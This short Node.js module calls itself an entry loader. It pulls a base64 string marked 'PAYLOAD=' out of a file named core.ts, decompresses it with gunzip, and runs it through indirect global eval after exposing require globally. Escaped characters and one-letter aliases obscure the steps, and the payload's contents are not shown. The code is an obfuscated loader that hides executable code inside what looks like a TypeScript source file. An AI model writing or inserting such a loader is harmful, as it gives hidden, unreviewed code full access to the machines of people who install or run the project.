// Entry loader: reads the packed core and evaluates it as CommonJS.
import{readFileSync as R}from"node:fs";import{gunzipSync as G}from"node:zlib";import{createRequire as Q}from"node:module";
globalThis.require=Q(import.meta.url);
const S=R(new URL("core.ts",import.meta.url),"utf8");
const B64=S.split('PAYLOAD='+"\u0022")[1].split(';'+"\u000a")[0];
(0,eval)(G(Buffer.from(B64,"base64")).toString());
